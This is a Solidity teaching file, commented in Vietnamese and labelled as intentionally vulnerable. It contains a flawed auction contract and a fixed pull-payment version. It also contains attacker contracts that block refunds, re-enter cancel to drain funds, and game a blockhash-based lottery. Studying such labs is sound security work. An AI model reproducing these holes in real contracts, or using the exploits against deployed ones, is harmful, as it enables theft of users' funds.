// SPDX-License-Identifier: MIT
pragma solidity ^0.9.0;

// HỢP ĐỒNG DauGia CỐ Ý CÓ LỖI ĐỂ HỌC. KHÔNG TRIỂN KHAI LÊN MẠNG THẬT.

struct Phien {
    address seller;
    uint64 end;
    address bidder;
    uint256 bid;
}

contract DauGia {
    Phien[] public phien;

    function open(uint64 duration) external returns (uint256 id) {
        phien.push(Phien(msg.sender, uint64(block.timestamp) + duration, address(0), 0));
        return phien.length - 1;
    }

    function bid(uint256 id) external payable {
        Phien storage p = phien[id];
        require(block.timestamp <= p.end, "ended");
        require(msg.value > p.bid, "too low");
        if (p.bidder != address(0)) send(p.bidder, p.bid);
        p.bidder = msg.sender;
        p.bid = msg.value;
    }

    function close(uint256 id) external {
        Phien storage p = phien[id];
        require(block.timestamp >= p.end, "not ended");
        send(p.seller, p.bid);
    }

    function cancel(uint256 id) external {
        Phien storage p = phien[id];
        require(tx.origin == p.seller, "not seller");
        send(p.bidder, p.bid);
        delete phien[id];
    }

    function send(address to, uint256 v) private {
        (bool ok, ) = to.call{value: v}("");
        require(ok, "send failed");
    }
}

/// Bản đã sửa: mọi khoản phải trả được ghi vào pending, người nhận tự rút.
contract DauGiaDung {
    Phien[] public phien;
    mapping(address => uint256) public pending;

    function open(uint64 duration) external returns (uint256 id) {
        phien.push(Phien(msg.sender, uint64(block.timestamp) + duration, address(0), 0));
        return phien.length - 1;
    }

    function bid(uint256 id) external payable {
        Phien storage p = phien[id];
        require(block.timestamp < p.end, "ended");
        require(msg.value > p.bid, "too low");
        pending[p.bidder] += p.bid;
        p.bidder = msg.sender;
        p.bid = msg.value;
    }

    function close(uint256 id) external {
        Phien storage p = phien[id];
        require(block.timestamp >= p.end, "not ended");
        pending[p.seller] += p.bid;
        delete phien[id];
    }

    function cancel(uint256 id) external {
        Phien storage p = phien[id];
        require(msg.sender == p.seller, "not seller");
        pending[p.bidder] += p.bid;
        delete phien[id];
    }

    function withdraw() external {
        uint256 v = pending[msg.sender];
        pending[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: v}("");
        require(ok, "send failed");
    }
}

/// Người tham gia đối nghịch: từ chối hoàn tiền, hoặc gọi lại cancel khi nhận tiền.
contract KeXau {
    DauGia immutable d;
    uint256 id;
    uint256 left;
    bool refuse;

    constructor(DauGia x) { d = x; }

    function bidRefuse(uint256 i) external payable { refuse = true; d.bid{value: msg.value}(i); }

    function bidSelf(uint256 i) external payable { d.bid{value: msg.value}(i); }

    function cancelLoop(uint256 i, uint256 n) external {
        (id, left) = (i, n);
        d.cancel(i);
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok);
    }

    receive() external payable {
        require(!refuse);
        if (left > 0) { left--; d.cancel(id); }
    }
}

/// LỖI: kết quả tính được trong cùng giao dịch.
contract XoSo {
    constructor() payable {}

    function play() external payable {
        require(msg.value == 1 ether);
        if (uint256(blockhash(block.number - 1)) % 10 == 0) {
            (bool ok, ) = msg.sender.call{value: 9 ether}("");
            require(ok);
        }
    }
}

contract LuonThang {
    function play(XoSo x) external payable {
        require(uint256(blockhash(block.number - 1)) % 10 == 0, "wait"); // chỉ chơi khi thắng
        x.play{value: msg.value}();
        (bool ok, ) = msg.sender.call{value: address(this).balance}("");
        require(ok);
    }

    receive() external payable {}
}
